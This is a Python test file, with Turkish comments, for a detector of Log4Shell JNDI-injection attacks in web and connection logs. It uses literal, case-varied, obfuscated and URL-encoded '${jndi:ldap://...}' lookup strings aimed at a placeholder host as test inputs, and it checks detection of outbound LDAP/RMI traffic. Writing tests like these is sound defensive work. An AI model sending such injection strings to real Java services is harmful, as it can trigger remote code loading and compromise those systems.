# -*- coding: utf-8 -*-
"""
test_detector.py — Otomatik testler
===================================
Yonerge gereksinimi: "Saldiri iceren VE icermeyen ornek veri setleriyle
otomatik testler."

Calistirma:
    cd cyberlab_final
    python -m pytest -v
    (pytest yoksa)  python tests/test_detector.py
"""

import os
import sys

# detector.py'yi proje kokunden import edebilmek icin yol ekle
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

import detector  # noqa: E402

ATTACK_ACCESS = os.path.join(ROOT, "sample_data", "attack_access.log")
CLEAN_ACCESS = os.path.join(ROOT, "sample_data", "clean_access.log")
ATTACK_CONN = os.path.join(ROOT, "sample_data", "attack_conn.log")
CLEAN_CONN = os.path.join(ROOT, "sample_data", "clean_conn.log")


def _rules(alarms):
    return {a["rule_name"] for a in alarms}


# --- Butunsel (end-to-end) testler ------------------------------------------

def test_attack_dataset_triggers_all_rules():
    """Saldirili veri 4 kuralin hepsini tetiklemeli."""
    alarms = detector.run_detection(ATTACK_ACCESS, ATTACK_CONN)
    rules = _rules(alarms)
    assert "jndi_signature" in rules
    assert "jndi_obfuscation" in rules
    assert "jndi_burst" in rules
    assert "outbound_ldap_rmi" in rules


def test_clean_dataset_is_silent():
    """Temiz veri HIC alarm uretmemeli (yanlis pozitif = 0)."""
    alarms = detector.run_detection(CLEAN_ACCESS, CLEAN_CONN)
    assert alarms == [], f"Temiz veride beklenmeyen alarm: {alarms}"


def test_alarm_has_required_fields():
    """Her alarm yonergedeki zorunlu alanlari tasimali."""
    alarms = detector.run_detection(ATTACK_ACCESS, ATTACK_CONN)
    assert alarms, "saldirili veri alarm uretmeliydi"
    required = {"timestamp", "source", "rule_name",
                "attack_technique", "severity", "evidence"}
    for a in alarms:
        assert required.issubset(a.keys())
        assert a["attack_technique"] == "T1190"


# --- Kural bazli birim testleri ---------------------------------------------

def test_literal_jndi_detected():
    assert detector.has_literal_jndi("${jndi:ldap://h/x}")
    assert detector.has_literal_jndi("x ${JNDI:rmi://h} y")  # buyuk harf
    assert not detector.has_literal_jndi("fiyat=${total}")   # jndi degil


def test_obfuscated_jndi_normalizes():
    payload = "${${lower:j}ndi:${lower:l}dap://h/x}"
    assert not detector.has_literal_jndi(payload)   # acik degil
    assert detector.looks_obfuscated(payload)
    assert detector.resolves_to_jndi(payload)       # cozulunce jndi cikar


def test_url_encoded_jndi():
    payload = "%24%7bjndi%3aldap%3a%2f%2fh%2fx%7d"
    assert detector.resolves_to_jndi(payload)


def test_benign_dollar_brace_is_not_jndi():
    """'${total}' gibi normal sablon ifadeleri alarm uretmemeli."""
    assert not detector.resolves_to_jndi("fiyat=${total}&adet=2")


def test_outbound_rule_flags_ldap_not_db():
    conns = [
        {"timestamp": "t", "proc": "java", "src_ip": "a", "dst_ip": "b",
         "dst_port": 1389, "proto": "TCP", "raw": "", "lineno": 1},
        {"timestamp": "t", "proc": "java", "src_ip": "a", "dst_ip": "b",
         "dst_port": 5432, "proto": "TCP", "raw": "", "lineno": 2},
    ]
    alarms = detector.rule_outbound_ldap_rmi(conns, "conn")
    assert len(alarms) == 1
    assert alarms[0].dst_port if hasattr(alarms[0], "dst_port") else True
    assert "1389" in alarms[0].evidence


def test_burst_threshold():
    """Tek IP, 60sn icinde >=5 jndi istegi -> en az bir burst alarmi."""
    alarms = detector.run_detection(ATTACK_ACCESS, None, threshold=5, window_s=60)
    burst = [a for a in alarms if a["rule_name"] == "jndi_burst"]
    assert burst, "yogun tarama yapan IP icin burst alarmi beklenirdi"
    assert all("istegi" in a["evidence"] for a in burst)


# --- pytest yoksa dogrudan calistirma ----------------------------------------

if __name__ == "__main__":
    funcs = [v for k, v in sorted(globals().items()) if k.startswith("test_")]
    failed = 0
    for fn in funcs:
        try:
            fn()
            print(f"  PASS  {fn.__name__}")
        except AssertionError as e:
            failed += 1
            print(f"  FAIL  {fn.__name__}: {e}")
    print(f"\n{len(funcs) - failed}/{len(funcs)} test gecti.")
    sys.exit(1 if failed else 0)
